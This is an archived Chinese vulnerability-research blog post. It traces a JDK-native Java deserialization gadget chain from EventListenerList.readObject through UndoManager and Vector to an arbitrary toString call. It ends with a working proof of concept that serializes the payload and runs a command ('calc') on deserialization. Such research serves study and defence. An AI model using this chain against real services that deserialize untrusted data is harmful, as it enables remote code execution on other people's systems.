---
title: EventListenerList触发任意toString
author: Infernity
blog_name: Infernity's Blog
blog_url: https://infernity.top/
source_url: https://infernity.top/2025/03/24/EventListenerList%E8%A7%A6%E5%8F%91%E4%BB%BB%E6%84%8FtoString
published_at: '2025-03-24'
archived_at: '2026-12-28'
category: 04-vuln-research
tags:
- JAVA
summary: 这是一条JDK原生toString链 readObject->toString 依赖：我这里用的是jdk8u66，链子的限制版本我还不是很清楚，希望各位师傅不吝赐教。 javax.swing.event.EventListenerList#readObject：
  可以看到这里我们需要找到能够强制转换为 EventLis...
license: 版权归原作者所有
content_hash: sha256:b6a4d0a4d3f33faed1368516e4ce9bdb0c9f1485760b4e5465c3ed706c6fa763
---

> **原文标题**：EventListenerList触发任意toString
> **作者 / 博客**：Infernity（[Infernity's Blog](https://infernity.top/)）
> **原文链接**：<https://infernity.top/2025/03/24/EventListenerList%E8%A7%A6%E5%8F%91%E4%BB%BB%E6%84%8FtoString>
> **发布日期**：2025-03-24 ｜ **归档日期**：2026-12-28
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

**这是一条JDK原生toString链** `readObject`->`toString`

依赖：我这里用的是jdk8u66，链子的限制版本我还不是很清楚，希望各位师傅不吝赐教。

---

## javax.swing.event.EventListenerList#readObject：

![EventListenerList_readObject](./images/01.webp)

可以看到这里我们需要找到能够强制转换为 EventListener 类型，并且实现 Serializable 接口的类。

这里找到的就是UndoManager类，它实现了UndoableEditListener接口。

![UndoManager](./images/02.webp)

而UndoableEditListener接口又继承了EventListener类。

![UndoableEditListener](./images/03.webp)

回来看UndoManager类也继承了CompoundEdit类，向上继承了AbstractUndoableEdit类，这个类继承了Serializable接口。

![AbstractUndoableEdit](./images/04.webp)

---

从readObject方法进入了add方法，第二个参数，l属性是UndoManager对象。
跟进add方法，可以看到，这里判断了传入的l对象是否是java.lang.Class类型，至于为什么是java.lang.Class ，在文章末尾会讲到。
那显然UndoManager对象不是java.lang.Class类型。所以这里就会进入到if语句里。

![add](./images/05.webp)

if里抛出了一个error，里面进行了字符串与对象的拼接，这里很明显就是隐式调用了UndoManager对象的`toString`方法了。

## javax.swing.undo.UndoManager#toString

`UndoManager#toString`方法：这里的limit和indexOfNextAdd两个属性都是int，没有可以利用的地方，继续向上进入`super.toString()`，也就是`CompoundEdit.toString()`

![UndoManager_toString](./images/06.webp)

`CompoundEdit.toString`方法：这里inProgress属性是int，而edits属性却是Vector类的对象。

![CompoundEdit_toString](./images/07.webp)

![CompoundEdit](./images/08.webp)

那这里同样的进行了字符串与对象的拼接，会隐式调用`Vector.toString`方法。

## java.util.Vector#toString

![Vector_toString](./images/09.webp)

继续跟进，到了`AbstractCollection.toString`：

![AbstractCollection_toString](./images/10.webp)

这里新建了一个迭代器，把对象传递给`StringBuilder.append`方法，我们可以通过`Vector.add`方法把恶意类添加进去。

![Vector_add](./images/11.webp)

继续跟进`StringBuilder.append`方法，

![StringBuilder_append](./images/12.webp)

跟进`valueOf`方法

![valueOf](./images/13.webp)

到这里，就完成了任意`toString`方法调用了。

---

最后需要注意的是，在最开始的EventListenerList#writeObject中，我们需要让UndoManager对象被这样写入：`s.writeObject(l);`，而这里的listenerList属性是一个对象列表，在writeObject中进行了一个for循环，在列表里的第双数位才会被`s.writeObject(l);`这样写入，所以我们需要在UndoManager对象前面在加一个Class。

回到最开始的问题上，这里我的poc里填的是`Class.class`，其实只要不是`UndoManager.class`就行。

![image](./images/14.webp)

![writeObject](./images/15.webp)

写一个测试类：

```java
import java.io.IOException;
import java.io.Serializable;

public class User implements Serializable {
    public String name;

    public User(String name) {
        this.name = name;
    }

    public String toString(){
        try {
            Runtime.getRuntime().exec("calc");
        } catch (IOException e) {
            throw new RuntimeException(e);
        }
        return "name: " + name;
    }
}
```

## poc：

```java
import javax.swing.event.EventListenerList;
import javax.swing.undo.UndoManager;
import java.io.*;
import java.lang.reflect.Field;
import java.util.Base64;
import java.util.Vector;

public class Main {
    public static void main(String[] args) throws Exception {
        User u = new User("Infernity");
        EventListenerList eventListenerList = getEventListenerList(u);

        String a = serialize(eventListenerList);
        unserialize(a);
    }

    public static EventListenerList getEventListenerList(Object obj) throws Exception{
        EventListenerList list = new EventListenerList();
        UndoManager undomanager = new UndoManager();

        //取出UndoManager类的父类CompoundEdit类的edits属性里的vector对象，并把需要触发toString的类add进去。
        Vector vector = (Vector) getFieldValue(undomanager, "edits");
        vector.add(obj);

        setValue(list, "listenerList", new Object[]{Class.class, undomanager});
        return list;
    }
    //反射改值
    public static void setValue(Object obj, String name, Object value) throws Exception{
        Field field = obj.getClass().getDeclaredField(name);
        field.setAccessible(true);
        field.set(obj, value);
    }

    //获取已实例化类中的值
    public static Object getFieldValue(final Object obj, final String fieldName) throws Exception {
        final Field field = getField(obj.getClass(), fieldName);
        return field.get(obj);
    }

    public static Field getField( final Class<?> clazz, final String fieldName ) throws Exception {
        try {
            Field field = clazz.getDeclaredField(fieldName);
            if (field != null)
                field.setAccessible(true);
            else if (clazz.getSuperclass() != null)
                field = getField(clazz.getSuperclass(), fieldName);

            return field;
        } catch (NoSuchFieldException e) {
            if (!clazz.getSuperclass().equals(Object.class)) {
                return getField(clazz.getSuperclass(), fieldName);
            }
            throw e;
        }
    }

    //提供需要序列化的类，返回base64后的字节码
    public static String serialize(Object obj) throws IOException {
        ByteArrayOutputStream byteArrayOutputStream = new ByteArrayOutputStream();
        ObjectOutputStream objectOutputStream = new ObjectOutputStream(byteArrayOutputStream);
        objectOutputStream.writeObject(obj);
        String poc = Base64.getEncoder().encodeToString(byteArrayOutputStream.toByteArray());
        return poc;
    }

    //提供base64后的字节码，进行反序列化
    public static void unserialize(String exp) throws IOException,ClassNotFoundException{
        byte[] bytes = Base64.getDecoder().decode(exp);
        ByteArrayInputStream byteArrayInputStream = new ByteArrayInputStream(bytes);
        ObjectInputStream objectInputStream = new ObjectInputStream(byteArrayInputStream);
        objectInputStream.readObject();
    }
}
```

![calc](./images/16.webp)
